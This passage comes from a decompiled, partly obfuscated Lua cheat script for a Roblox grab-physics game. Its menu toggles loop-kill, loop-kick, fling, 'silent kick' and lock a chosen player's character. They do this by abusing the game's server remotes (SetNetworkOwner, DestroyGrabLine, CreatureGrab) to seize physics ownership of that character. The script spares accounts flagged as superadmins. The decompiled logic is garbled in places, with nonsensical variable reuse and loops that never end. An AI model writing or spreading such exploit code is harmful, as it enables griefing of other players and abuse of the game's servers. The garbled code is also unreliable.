                d = r203[r16[r15(v2, 6074019629836)]];
                
                if d then
                    d = r203;
                    
                    d.Destroy(d);
                end;
                
                return; 
            end);
            
            return; 
        end;
        executeKick = function(...)
            if not r189 then
                return;
            end;
            
            d = r24;
            
            h = d.FindFirstChild(d, r189);
            e = h and h.Character;
            v1 = e and e.FindFirstChild(e, "HumanoidRootPart");
            u = e and e.FindFirstChild(e, "Head");
            
            if e then
                
                g = e.FindFirstChild(e, "Humanoid");
            end;
            
            j = isTooHigh;
            
            if v1 then
                if u then
                    R = g;
                end;
                
                d = r24;
                v4 = u;
            end;
            
            d = j;
            
            if not v1 or e.Health <= 0 then
                return;
            end;
            
            if isTooHigh(h) then
                return;
            end;
            
            if h.FindFirstChild(h, "InPlot") and h.InPlot.Value then
                return;
            end;
            
            d = r26.Character;
            
            v9 = u.FindFirstChild(u, "PartOwner");
            
            if not (v9 and d.FindFirstChild(d, "HumanoidRootPart")) then
                return;
            end;
            
            v9.PivotTo(v9, CFrame.new(v1.Position + Vector3.new(0, 0, -3)));
            
            DisableCollisions(e);
            
            d = SetNetworkOwner;
            
            d.FireServer(d, v1, v1.CFrame);
            task.wait();
            v9.PivotTo(v9, v9.GetPivot(v9));
            task.wait(.1);
            
            d = DestroyGrabLine;
            
            d.FireServer(d, v1);
            task.wait(.1);
            R = u.FindFirstChild(u, "PartOwner");
            
            if R then
                g = R.Value == r26.Name;
            end;
            
            if R then
                sendToSky(v1, e);
            end;
            
            return; 
        end;
        StartLoopKick = function(...)
            d = r191;
            
            if d then
                d = r191;
                
                d.Disconnect(d);
            end;
            
            r192 = true;
            g = r25.Heartbeat;
            
            r191 = g.Connect(g, function(...)
                if r192 then
                    executeKick();
                end;
                
                return; 
            end);
            
            return; 
        end;
        StopLoopKick = function(...)
            r192 = false;
            
            if r191 then
                g = r191;
                
                g.Disconnect(g);
            end;
            
            return; 
        end;
        LoopFling = {
            ["on"] = false,
            ["targets"] = {},
            ["tpSpeed"] = .3,
            ["magnetRange"] = 5,
            ["stay"] = 0.5,
            ["back"] = 0.5
        };
        tpTo = function(arg1_132, ...)
            d = r26.Character;
            e = not v1;
            g = d;
            v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
            
            if not v1 then
                return;
            end;
            
            for u = 1, 5 do
                j = u;
                g = v1.CFrame;
                
                v1.CFrame = g.Lerp(g, arg1_132, LoopFling.tpSpeed);
                
                task.wait(.02); 
            end;
            
            return; 
        end;
        stick = function(arg1_133, ...)
            h = arg1_133;
            d = r26.Character;
            e = (v1.Position - h.Position).Magnitude < LoopFling.magnetRange;
            g = d;
            v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
            
            if not v1 then
                return;
            end;
            
            if (v1.Position - h.Position).Magnitude < LoopFling.magnetRange then
                v1.CFrame = h.CFrame + Vector3.new(0, 0, -1);
                
                v1.Velocity = Vector3.new(0, 0, 0);
            end;
            
            return; 
        end;
        execFling = function(arg1_134, ...)
            h = arg1_134;
            
            e = h.FindFirstChildOfClass(h, "Humanoid");
            d = h.FindFirstChild(h, "HumanoidRootPart");
            u = SetNetworkOwner;
            v1 = LoopFling.on;
            
            if e then
                g = d;
            end;
            
            d = u;
            
            if not e then
                return;
            end;
            
            d = SetNetworkOwner;
            
            d.FireServer(d, v1, v1.CFrame);
            u = Instance.new("BodyVelocity");
            u.MaxForce = Vector3.new(100000, 100000, 100000);
            u.Velocity = Vector3.new(0, 1000, 0);
            u.Parent = v1;
            
            while LoopFling.on do
                d = "Velocity";
                v9 = d;
                
                if true then
                    
                    v4 = Vector3.new(0, 1000, 0);
                end;
                
                d = d;
                g = v2;
                
                if v2 then
                    d = d;
                    
                    u[d] = g;
                    
                    v2 = not true;
                    
                    task.wait(0.5);
                else
                    
                    g = Vector3.new(0, -1000, 0);
                end; 
            end;
            
            u.Destroy(u);
            
            return; 
        end;
        startFlingFor = function(arg1_135, ...)
            h = arg1_135;
            
            if not h then
                return;
            end;
            
            while LoopFling.on do
                d = h.Character;
                e = r204;
                v1 = e and d.FindFirstChild(d, "HumanoidRootPart");
                
                if v1 then
                    tpTo(v1.CFrame + Vector3.new(0, 0, -2));
                    
                    task.wait(.1);
                    
                    stick(v1);
                    
                    execFling(e);
                    
                    task.wait(LoopFling.stay);
                end;
                
                if r204 then
                    tpTo(r204);
                    
                    task.wait(LoopFling.back);
                end;
                
                task.wait(); 
            end;
            
            return; 
        end;
        autoFlingLoop = function(...)
            while LoopFling.on do
                d = ipairs;
                u = LoopFling;
                v1 = u.targets;
                e = u[3];
                h = u[2];
                
                for e, v2 in d(g) do
                    d = r24;
                    u = e;
                    
                    r205 = d.FindFirstChild(d, v2);
                    
                    if r205 and r205.Character then
                        task.spawn(function(...)
                            startFlingFor(r205);
                            
                            return; 
                        end);
                    end; 
                end;
                
                task.wait(.1); 
            end;
            
            return; 
        end;
        StartLoopBounce = function(arg1_136, ...)
            h = arg1_136;
            
            if not h or h == "" then
                return;
            end;
            
            d = r26.Character;
            g = d;
            v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
            
            if v1 then
                r204 = v1.CFrame;
            end;
            
            LoopFling.on = true;
            LoopFling.targets = {
                h
            };
            
            task.spawn(autoFlingLoop);
            
            return; 
        end;
        StopLoopBounce = function(...)
            LoopFling.on = false;
            
            h = r204;
            
            task.wait(.1);
            
            e = r26.Character;
            
            if e then
                
                g = e.FindFirstChild(e, "HumanoidRootPart");
            end;
            
            if e then
                g = r204;
            end;
            
            d = u;
            
            if e then
                u = r204;
                
                e.CFrame = u;
            end;
            
            return; 
        end;
        vm70 = LoopTab;
        
        vm70.CreateLabel(vm70, "TARGET", "user");
        
        vm70 = LoopTab;
        LoopPlayerDropdown = vm70.CreateDropdown(vm70, {
            ["Name"] = "Select Player",
            ["Options"] = {},
            ["CurrentOption"] = {},
            ["MultipleOptions"] = false,
            ["Flag"] = "LoopPlayerDropdown",
            ["Callback"] = function(arg1_137, ...)
                d = arg1_137[1];
                
                r189 = d.match(d, "@([%w_]+)");
                
                return; 
            end
        });
        LoopGetRole = function(arg1_138, ...)
            if v10[string.lower(arg1_138)] then
                return "superadmin";
            end; 
        end;
        LoopOptionText = function(arg1_139, ...)
            h = arg1_139;
            
            return string.format("\xf0\x9f\x91\xa4 @%s (%s)", h.Name, h.DisplayName or ""); 
        end;
        LoopRefreshDropdown = function(...)
            h = {};
            u = B[v1];
            e = u[2];
            u = u[1];
            
            for v1, v9 in ipairs(u.GetPlayers(u)) do
                v2 = v1;
                
                if v9 ~= r26 then
                    if LoopGetRole(v9.Name) ~= "superadmin" then
                        table.insert(h, LoopOptionText(v9));
                    end;
                end; 
            end;
            
            d = LoopPlayerDropdown;
            
            d.Refresh(d, h);
            
            return; 
        end;
        vm70 = r24.PlayerAdded;
        
        vm70.Connect(vm70, function(...)
            local o = {
                144,
                143
            };
            
            task.wait(.1);
            
            if r16 then
                h = r15;
                g = h;
                h = g and h.FindFirstChild(h, r15);
                
                if h then
                    g = h.Character;
                end;
                
                if h then
                    if _G.MaxMissiles == 1 then
                        if not B[o[6]] and not B[o[7]] then
                            spawnBombs();
                            
                            task.wait(.3);
                            
                            if #B[o[8]] >= 1 then
                                explodeOnTarget(h);
                            end;
                        end;
                    else
                        if #B[o[8]] < _G.MaxMissiles and not B[o[6]] then
                            spawnBombs();
                        end;
                        
                        if #B[o[8]] >= _G.MaxMissiles and not B[o[7]] then
                            
                            e = explodeOnTarget(h);
                            
                            if e then
                                task.wait(.4);
                            end;
                        end;
                    end;
                end;
            end;
            
            return; 
        end);
        
        vm70 = r24.PlayerRemoving;
        
        vm70.Connect(vm70, function(...)
            task.wait(0.5);
            
            LoopRefreshDropdown();
            
            return; 
        end);
        
        LoopRefreshDropdown();
        
        vm70 = LoopTab;
        
        vm70.CreateLabel(vm70, "Harmless", "shield");
        
        vm70 = LoopTab;
        
        vm70.CreateButton(vm70, {
            ["Name"] = "Bring   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(210,8,255)\">SUMMON</font>",
            ["Callback"] = function(...)
                if not r189 then
                    return;
                end;
                
                d = game;
                
                h = d.GetService(d, "Players");
                d = game;
                
                d.GetService(d, "ReplicatedStorage");
                
                v1 = h.LocalPlayer;
                u = v1.Character;
                g = u;
                
                if u then
                    u = r189;
                    v9 = u.WaitForChild(u, "HumanoidRootPart").CFrame;
                    
                    if not h.FindFirstChild(h, r189) then
                        return;
                    end;
                else
                    u = v1.CharacterAdded;
                    
                    g = u.Wait(u);
                end; 
            end
        });
        
        local function r206(arg1_140, ...)
            e = r24.LocalPlayer;
            
            if not e then
                return;
            end;
            
            v1 = e.Character;
            
            if not v1 then
                return;
            end;
            
            r207 = v1.FindFirstChildOfClass(v1, "Humanoid");
            v2 = v1.FindFirstChild(v1, "HumanoidRootPart");
            
            if not r207 or not v2 then
                return;
            end;
            
            d = r24;
            
            v9 = d.FindFirstChild(d, arg1_140);
            
            if not v9 or not v9.Character then
                return;
            end;
            
            d = v9.Character;
            
            r208 = d.FindFirstChild(d, "HumanoidRootPart");
            
            if not r208 then
                return;
            end;
            
            r209 = v2.CFrame;
            
            r210 = r194();
            
            if not r210 then
                r198();
                
                task.wait(.6);
                
                r210 = r194();
            end;
            
            if not r210 then
                r196();
                
                task.wait(1.7);
                
                r210 = r194();
            end;
            
            if not r210 or not r210.PrimaryPart then
                return;
            end;
            
            d = r210;
            
            r211 = d.FindFirstChild(d, "VehicleSeat");
            
            if not r211 then
                return;
            end;
            
            pcall(function(...)
                d = r211;
                
                d.Sit(d, r207);
                
                return; 
            end);
            
            task.wait(.4);
            
            if r207.SeatPart ~= r211 then
                return;
            end;
            
            d = r210;
            
            v15 = d.FindFirstChild(d, "BlobmanSeatAndOwnerScript");
            
            while tick() - tick() < 10 do
                Y = r15;
                
                if not v9.Character or not r208 then
                    
                else
                    pcall(function(...)
                        d = r210;
                        
                        d.SetPrimaryPartCFrame(d, r208.CFrame * CFrame.new(0, 0, -4));
                        
                        return; 
                    end);
                    
                    f = r210;
                    Y = "LeftDetector";
                    r212 = f.FindFirstChild(f, Y) or f.FindFirstChild(f, "RightDetector");
                    r213 = r212 and Y.FindFirstChild(Y, "LeftWeld");
                    
                    if r212 and r213 then
                        
                        r214 = v15.FindFirstChild(v15, "CreatureGrab");
                        
                        if r214 then
                            pcall(function(...)
                                d = r214;
                                
                                d.FireServer(d, r212, r208, r213);
                                
                                return; 
                            end);
                        end;
                    end;
                    
                    if r213 and (r213.Attachment0 and r213.Attachment0.Parent == r208) then
                        X = true;
                    else
                        task.wait(.1);
                    end;
                end; 
            end;
            
            if not false then
                v12 = r34;
                
                v12.Notify(v12, {
                    ["Title"] = "Error",
                    ["Content"] = "Cannot Grab the person.",
                    ["Duration"] = 5,
                    ["Image"] = "x"
                });
                
                pcall(function(...)
                    d = r37.MenuToys.DestroyToy;
                    
                    d.FireServer(d, r210);
                    
                    return; 
                end);
                
                v2.CFrame = r209;
                
                return;
            end;
            
            pcall(function(...)
                
                r208.CFrame = CFrame.new(r209.Position + r209.LookVector * 5);
                
                return; 
            end);
            
            v2.CFrame = r209;
            
            task.wait(.4);
            
            if v15 then
                
                r215 = v15.FindFirstChild(v15, "CreatureDrop");
                f = r210;
                v12 = f.FindFirstChild(f, "LeftDetector") or f.FindFirstChild(f, "RightDetector");
                
                if v12 then
                    d = tick() - R < 10;
                    b = v12.FindFirstChild(v12, "LeftWeld") or v12.FindFirstChild(v12, "RightWeld");
                end;
                
                r216 = v12;
                d = tick() - R < 10;
                
                if r215 and r216 then
                    pcall(function(...)
                        d = r215;
                        
                        d.FireServer(d, r216);
                        
                        return; 
                    end);
                end;
            end;
            
            task.delay(0.25, function(...)
                pcall(function(...)
                    h = r37;
                    d = h.MenuToys.DestroyToy;
                    
                    d.FireServer(d, r210);
                    
                    return; 
                end);
                
                return; 
            end);
            
            return; 
        end;
        
        vm116 = LoopTab;
        
        vm116.CreateButton(vm116, {
            ["Name"] = "Bring  <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(12,8,234)\">SUMMON</font>",
            ["Callback"] = function(...)
                if r189 then
                    r206(r189);
                end;
                
                return; 
            end
        });
        
        r217 = false;
        vm116 = LoopTab;
        
        vm116.CreateToggle(vm116, {
            ["Name"] = "Spectate   <font face=\"GothamBlack\" color=\"rgb(0,145,255)\">VIEW</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ViewPlayer",
            ["Callback"] = function(arg1_141, ...)
                h = arg1_141;
                d = game;
                
                e = d.GetService(d, "Players");
                u = workspace.CurrentCamera;
                
                if not r189 then
                    return;
                end;
                
                v2 = e.FindFirstChild(e, r189);
                
                if h then
                    if v2 then
                        P = v2.Character;
                        
                        if P then
                            P = v2.Character;
                            
                            j = P.FindFirstChild(P, "Head");
                        end;
                        
                        e.FindFirstChild(e, r189);
                        
                        v9 = P;
                    end;
                    
                    e.FindFirstChild(e, r189);
                    
                    g = v2;
                end;
                
                if h then
                    r217 = true;
                    v9 = v2.Character;
                    
                    u.CameraSubject = v9.FindFirstChild(v9, "Humanoid");
                    u.CameraType = Enum.CameraType.Custom;
                else
                    r217 = false;
                    v4 = e.LocalPlayer.Character;
                    
                    u.CameraSubject = v4.FindFirstChild(v4, "Humanoid");
                    u.CameraType = Enum.CameraType.Custom;
                end;
                
                return; 
            end
        });
        
        r218 = false;
        vm116 = LoopTab;
        
        vm116.CreateToggle(vm116, {
            ["Name"] = "Loop Teleport   <font face=\"GothamBlack\" color=\"rgb(8,240,45)\">SMOOTH</font>    <font face=\"GothamBlack\" color=\"rgb(255,255,38)\">TP</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopTeleport",
            ["Callback"] = function(arg1_142, ...)
                h = arg1_142;
                d = game;
                
                r220 = d.GetService(d, "Players");
                v1 = r220.LocalPlayer;
                u = v1.Character;
                g = u;
                
                if u then
                    
                    r221 = u.WaitForChild(u, "HumanoidRootPart");
                    r218 = arg1_142;
                    
                    if r219 then
                        g = r219;
                        
                        g.Disconnect(g);
                    end;
                    
                    v9 = r218;
                    
                    if v9 then
                        v4 = game;
                        v9 = v4.GetService(v4, "RunService").RenderStepped;
                        
                        r219 = v9.Connect(v9, function(arg1_143, ...)
                            h = arg1_143;
                            
                            if not r189 then
                                return;
                            end;
                            
                            d = r220;
                            
                            e = d.FindFirstChild(d, r189);
                            
                            if e then
                                j = r15;
                                v2 = e.Character;
                                g = v2 and v2.FindFirstChild(v2, "HumanoidRootPart");
                                d = r220;
                            end;
                            
                            if e then
                                j = 25478631075416;
                                u = B[v2].CFrame;
                                
                                B[v2].CFrame = u.Lerp(u, e[r16[r15("{\xb6\xb8\x9e\x17\x8e\xe3Q\xa1", j)]].HumanoidRootPart.CFrame * CFrame.new(2, 0, 0), .2);
                            end;
                            
                            return; 
                        end);
                    end;
                    
                    return;
                else
                    u = v1.CharacterAdded;
                    
                    g = u.Wait(u);
                end; 
            end
        });
        
        vm116 = LoopTab;
        Label = vm116.CreateLabel(vm116, "Kill", "flame");
        vm116 = game;
        r222 = vm116.GetService(vm116, "Players");
        r223 = false;
        
        local function r224(...)
            if not r223 then
                return;
            end;
            
            if not r189 then
                return;
            end;
            
            h = r222.LocalPlayer;
            
            if not h or not h.Character then
                return;
            end;
            
            e = h.Character;
            
            r225 = e.FindFirstChildOfClass(e, "Humanoid");
            r226 = e.FindFirstChild(e, "HumanoidRootPart");
            
            if not r225 or not r226 then
                return;
            end;
            
            d = r222;
            
            v2 = d.FindFirstChild(d, r189);
            
            if not v2 or not v2.Character then
                return;
            end;
            
            d = v2.Character;
            
            r227 = d.FindFirstChildOfClass(d, "Humanoid");
            d = v2.Character;
            r228 = d.FindFirstChild(d, "HumanoidRootPart");
            
            if not r227 or (not r228 or r227.Health <= 0) then
                return;
            end;
            
            if r228.Position.Y > 100000 then
                return;
            end;
            
            r229 = r226.CFrame;
            r230 = r225.SeatPart and r225.SeatPart.Parent;
            
            if not r230 or r230.Name ~= "CreatureBlobman" then
                
                r230 = r194();
                
                if not r230 then
                    r196();
                    
                    task.wait(1.6);
                    
                    r230 = r194();
                end;
                
                if not r230 or not r230.PrimaryPart then
                    return;
                end;
                
                d = r230;
                
                r231 = d.FindFirstChild(d, "VehicleSeat");
                
                if not r231 then
                    return;
                end;
                
                pcall(function(...)
                    d = r231;
                    
                    d.Sit(d, r225);
                    
                    return; 
                end);
                
                task.wait(.35);
                
                if r225.SeatPart ~= r231 then
                    return;
                end;
            end;
            
            if not r230 or not r230.PrimaryPart then
                return;
            end;
            
            r232 = r230.PrimaryPart.CFrame;
            
            pcall(function(...)
                d = r230;
                
                d.SetPrimaryPartCFrame(d, r228.CFrame * CFrame.new(0, 0, -3));
                
                return; 
            end);
            
            task.wait(.15);
            
            N = r230;
            t = r16;
            r233 = N.FindFirstChild(N, "LeftDetector") or N.FindFirstChild(N, "RightDetector");
            r234 = r233 and t.FindFirstChild(t, "LeftWeld");
            Y = 1322253517415;
            d = r230;
            X = d.FindFirstChild(d, r16[r15("\x05\xd2\xe6\x13\x1b\x81@\x00\xa3\xb9%#gHu\xfc\x84\xb5\x88o2y6\x1f\xe2", Y)]);
            
            if X then
                
                v12 = X.FindFirstChild(X, "CreatureGrab");
            end;
            
            r235 = X;
            
            if X then
                
                v12 = X.FindFirstChild(X, "CreatureRelease");
            end;
            
            r236 = X;
            f = r233;
            v12 = "task";
            
            if f then
                Y = r234;
                
                if Y then
                    f = r235 and r236;
                    d = B[R];
                end;
                
                d = B[R];
                v12 = Y;
            end;
            
            if v12 then
                for f = 1, 4 do
                    v12 = f;
                    
                    if not r223 then
                        
                    else
                        if not v2.Character then
                            
                        else
                            pcall(function(...)
                                d = r235;
                                
                                d.FireServer(d, r233, r228, r234);
                                
                                return; 
                            end);
                            
                            task.wait(.05);
                            
                            pcall(function(...)
                                r227.RigType = Enum.HumanoidRigType.R15;
                                r227.PlatformStand = true;
                                
                                d = r227;
                                
                                d.ChangeState(d, Enum.HumanoidStateType.Physics);
                                
                                d = r227;
                                
                                d.TakeDamage(d, 100);
                                
                                r227.Health = 0;
                                
                                return; 
                            end);
                            
                            task.wait(.05);
                            task.wait(.05);
                            
                            pcall(function(...)
                                d = r236;
                                
                                d.FireServer(d, r234, r228);
                                
                                return; 
                            end);
                            
                            task.wait(.08);
                        end;
                    end; 
                end;
            end;
            
            task.wait(.1);
            
            pcall(function(...)
                r226.CFrame = r229;
                
                return; 
            end);
            pcall(function(...)
                d = r230;
                
                d.SetPrimaryPartCFrame(d, r232);
                
                return; 
            end);
            
            return; 
        end;
        
        vm100 = LoopTab;
        
        vm100.CreateToggle(vm100, {
            ["Name"] = "Loop BlobKill   <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>  <font face=\"GothamBlack\" color=\"rgb(255,100,0)\">PURGE</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopBlobKillToggle",
            ["Callback"] = function(arg1_144, ...)
                h = arg1_144;
                r223 = h;
                
                if h then
                    task.spawn(function(...)
                        v1 = r224;
                        
                        h.torso.CanCollide = true;
                        
                        if h.head and h.head.Parent then
                            h.head.CanCollide = true;
                        end;
                        
                        if h.hrp and h.hrp.Parent then
                            h.hrp.CanCollide = true;
                        end;
                        
                        v2 = "limbs";
                        u = h[v2];
                        e = v2[2];
                        u = v2[1];
                        
                        for v1, v9 in ipairs(u) do
                            v2 = v1;
                            
                            if v9.part and v9.part.Parent then
                                v9.part.CanCollide = true;
                            end; 
                        end;
                        
                        return; 
                    end);
                end;
                
                return; 
            end
        });
        
        vm100 = LoopTab;
        
        vm100.CreateToggle(vm100, {
            ["Name"] = "Loop Kill   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(8,0,255)\">KILL</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopKillToggle",
            ["Callback"] = function(arg1_145, ...)
                if arg1_145 then
                    StartLoopKill();
                else
                    StopLoopKill();
                end;
                
                return; 
            end
        });
        
        vm100 = LoopTab;
        Label = vm100.CreateLabel(vm100, "Kick", "ban");
        vm100 = LoopTab;
        
        vm100.CreateToggle(vm100, {
            ["Name"] = "Loop Kick   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(255,100,200)\">KICK</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LoopKickToggle",
            ["Callback"] = function(arg1_146, ...)
                if arg1_146 then
                    StartLoopKick();
                else
                    StopLoopKick();
                end;
                
                return; 
            end
        });
        
        vm100 = r222.LocalPlayer.CharacterAdded;
        
        vm100.Connect(vm100, function(arg1_147, ...)
            h = arg1_147;
            
            initCharAttrs();
            
            d = h.WaitForChild(h, "Humanoid", 5);
            
            if d then
                d = d.Died;
                
                d.Connect(d, function(...)
                    d = r200;
                    
                    d.detach(d);
                    
                    return; 
                end);
            end;
            
            return; 
        end);
        
        if r222.LocalPlayer.Character then
            initCharAttrs();
        end;
        
        r237 = false;
        KickGrabConnection = nil;
        
        if kickbp then
            vm164 = kickbp;
            
            vm164.Destroy(vm164);
            
            kickbp = nil;
        end;
        
        if kickbg then
            vm106 = kickbg;
            
            vm106.Destroy(vm106);
            
            kickbg = nil;
        end;
        
        vm80 = LoopTab;
        
        vm80.CreateToggle(vm80, {
            ["Name"] = "Spam Kick Grab   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">GRAB</font>    <font face=\"GothamBlack\" color=\"rgb(120,0,0)\">OP+</font>   <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">KICK</font>\t<font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "KickGrabToggle",
            ["Callback"] = function(arg1_148, ...)
                r237 = arg1_148;
                
                if r237 then
                    task.spawn(function(...)
                        while r237 do
                            if not r189 then
                                v1 = r15;
                                
                                task.wait(.1);
                            else
                                d = r222;
                                
                                h = d.FindFirstChild(d, r189);
                                
                                if not h then
                                    task.wait(.1);
                                else
                                    if h.FindFirstChild(h, "InPlot") and h.InPlot.Value then
                                        task.wait(.1);
                                    end;
                                    
                                    d = h.Character;
                                    v1 = e and d.FindFirstChild(d, "HumanoidRootPart");
                                    u = e and d.FindFirstChild(d, "Head");
                                    v2 = e and d.FindFirstChild(d, "Humanoid");
                                    d = r26.Character;
                                    g = d;
                                    v4 = g and d.FindFirstChild(d, "HumanoidRootPart");
                                    
                                    if v1 then
                                        if u then
                                            if v2 then
                                                t = g and d.FindFirstChild(d, "HumanoidRootPart");
                                            end;
                                            
                                            d = r26[H];
                                            v15 = v2;
                                        end;
                                        
                                        d = r26[H];
                                        X = u;
                                    end;
                                    
                                    d = d;
                                    
                                    if not v1 or v2.Health <= 0 then
                                        task.wait(.1);
                                    else
                                        d = GetPartOwner;
                                        
                                        if (v1.Position - v4.Position).Magnitude > 30 and d(u) ~= r26.Name then
                                            v4.CFrame = v1.CFrame * CFrame.new(0, 5, 0);
                                            
                                            task.wait(.05);
                                            
                                            for X = 1, 20 do
                                                t = X;
                                                d = SetNetworkOwner;
                                                
                                                d.FireServer(d, v1, v1.CFrame);
                                                
                                                if GetPartOwner(u) == r26.Name then
                                                    
                                                else
                                                    task.wait();
                                                end; 
                                            end;
                                            
                                            v4.CFrame = v4.CFrame;
                                        else
                                            d = d(u) ~= r26.Name;
                                            
                                            if d then
                                                d = SetNetworkOwner;
                                                
                                                d.FireServer(d, v1, v1.CFrame);
                                            end;
                                            
                                            for X = 1, 4 do
                                                d = DestroyGrabLine;
                                                H = X;
                                                
                                                d.FireServer(d, v1);
                                                task.wait();
                                                
                                                d = SetNetworkOwner;
                                                
                                                d.FireServer(d, v1, v1.CFrame); 
                                            end;
                                            
                                            if not kickbp or kickbp.Parent ~= v1 then
                                                
                                                kickbp = Instance.new("BodyPosition");
                                                kickbp.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                                                kickbp.D = 200;
                                                kickbp.Parent = v1;
                                            end;
                                            
                                            kickbp.Position = (g and d.FindFirstChild(d, "HumanoidRootPart")).Position + Vector3.new(0, 20, 0);
                                            
                                            if not kickbg or kickbg.Parent ~= v1 then
                                                
                                                kickbg = Instance.new("BodyGyro");
                                                kickbg.MaxTorque = Vector3.new(math.huge, math.huge, math.huge);
                                                kickbg.D = 100;
                                                kickbg.CFrame = CFrame.new(0, 0, 0);
                                                kickbg.Parent = v1;
                                            end;
                                            
                                            d = r25.RenderStepped;
                                            
                                            d.Wait(d);
                                        end;
                                    end;
                                end;
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    r237 = false;
                    
                    task.spawn(function(...)
                        for h = 1, 10 do
                            v2 = h;
                            
                            if kickbp then
                                d = kickbp;
                                
                                d.Destroy(d);
                                
                                kickbp = nil;
                            end;
                            
                            if kickbg then
                                g = kickbg;
                                
                                g.Destroy(g);
                                
                                kickbg = nil;
                            end;
                            
                            task.wait(.1); 
                        end;
                        
                        return; 
                    end);
                    
                    if KickGrabConnection then
                        e = KickGrabConnection;
                        
                        e.Disconnect(e);
                        
                        KickGrabConnection = nil;
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm80 = LoopTab;
        
        vm80.CreateButton(vm80, {
            ["Name"] = "Silent Kick    <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(150,150,150)\">GHOST</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>",
            ["Callback"] = function(...)
                d = game;
                
                h = d.GetService(d, "Players");
                d = game;
                r238 = d.GetService(d, "ReplicatedStorage");
                u = h.LocalPlayer.Character;
                
                if not u then
                    return;
                end;
                
                r239 = u.FindFirstChildOfClass(u, "Humanoid");
                d = u.FindFirstChild(u, "HumanoidRootPart");
                r240 = d;
                v4 = h.FindFirstChild(h, r189);
                d = v4;
                
                if not (r239 and r240) then
                    return;
                end;
                
                if not r189 then
                    return;
                end;
                
                v4 = h.FindFirstChild(h, r189);
                
                if not v4 or not v4.Character then
                    return;
                end;
                
                d = v4.Character;
                
                r241 = d.FindFirstChild(d, "HumanoidRootPart");
                
                if not r241 then
                    return;
                end;
                
                local function R(arg1_149, ...)
                    d = arg1_149.ReceiveAge == 0;
                    
                    return d; 
                end;
                
                if R(r241) then
                    return;
                end;
                
                P = r194() or r198();
                
                if not P then
                    r196();
                    
                    P = r194();
                end;
                
                if not P or not P.PrimaryPart then
                    return;
                end;
                
                H = r240.CFrame;
                X = P.PrimaryPart.CFrame;
                r242 = P.FindFirstChild(P, "VehicleSeat") or 0;
                d = r242;
                
                task.wait(.1);
                
                pcall(function(...)
                    d = r242;
                    
                    d.Sit(d, r239);
                    
                    return; 
                end);
                
                P.SetPrimaryPartCFrame(P, r241.CFrame * CFrame.new(0, 0, -4));
                task.wait(.2);
                
                pcall(function(...)
                    d = r238.GrabEvents.SetNetworkOwner;
                    
                    d.FireServer(d, r241, r241.CFrame);
                    
                    return; 
                end);
                
                task.wait(.15);
                
                while 0 < 40 do
                    task.wait(.05);
                    
                    v12 = 0 + 1;
                    
                    if R(r241) then
                    else
                    end; 
                end;
                
                if not R(r241) then
                    f = B[v9].CFrame;
                    
                    r240.CFrame = f;
                    
                    if P.PrimaryPart then
                        P.SetPrimaryPartCFrame(P, X);
                    end;
                    
                    return;
                end;
                
                r241.CFrame = r241.CFrame + Vector3.new(0, 30, 0);
                
                task.wait(.1);
                
                pcall(function(...)
                    d = r238.GrabEvents.DestroyGrabLine;
                    
                    d.FireServer(d, r241);
                    
                    return; 
                end);
                
                r243 = P.FindFirstChild(P, "LeftDetector");
                
                if r243 then
                    t = r243;
                    
                    r244 = t.FindFirstChild(t, "LeftWeld");
                    r245 = P.FindFirstChild(P, "BlobmanSeatAndOwnerScript");
                    d = v12 < 40;
                    
                    if r245 and r244 then
                        pcall(function(...)
                            d = r245.CreatureGrab;
                            
                            d.FireServer(d, r243, r240, r244);
                            task.wait(.1);
                            
                            d = r245.CreatureGrab;
                            
                            d.FireServer(d, r243, r241, r244);
                            task.wait(.1);
                            
                            d = r245.CreatureDrop;
                            
                            d.FireServer(d, r244);
                            
                            return; 
                        end);
                    end;
                end;
                
                task.wait(.6);
                
                r240.CFrame = H;
                
                if P.PrimaryPart then
                    P.SetPrimaryPartCFrame(P, X);
                end;
                
                return; 
            end
        });
        
        vm80 = LoopTab;
        Label = vm80.CreateLabel(vm80, "Lock", "lock-keyhole");
        vm153 = LoopTab;
        r246 = vm153.CreateToggle(vm153, {
            ["Name"] = "Basic Lock   <font face=\"GothamBlack\" color=\"rgb(255,251,0)\">BLOBMAN</font>   <font face=\"GothamBlack\" color=\"rgb(0,255,77)\">LOCK</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LockTarget1Toggle",
            ["Callback"] = function(arg1_150, ...)
                if arg1_150 then
                    d = r247;
                    
                    if d then
                        d = r247;
                        
                        d.Set(d, false);
                    end;
                    
                    d = r248;
                    
                    if d then
                        d = r248;
                        
                        d.Set(d, false);
                    end;
                    
                    LockTarget1Active = true;
                    
                    task.spawn(function(...)
                        d = LockTarget1Active;
                        
                        while d do
                            if not r189 then
                                v1 = r15;
                                
                                task.wait();
                            end;
                            
                            d = r222;
                            
                            h = d.FindFirstChild(d, r189);
                            
                            if not h or not h.Character then
                                task.wait();
                            else
                                d = h.Character;
                                H = r16;
                                
                                e = d.FindFirstChild(d, "HumanoidRootPart");
                                
                                if not e then
                                    task.wait();
                                else
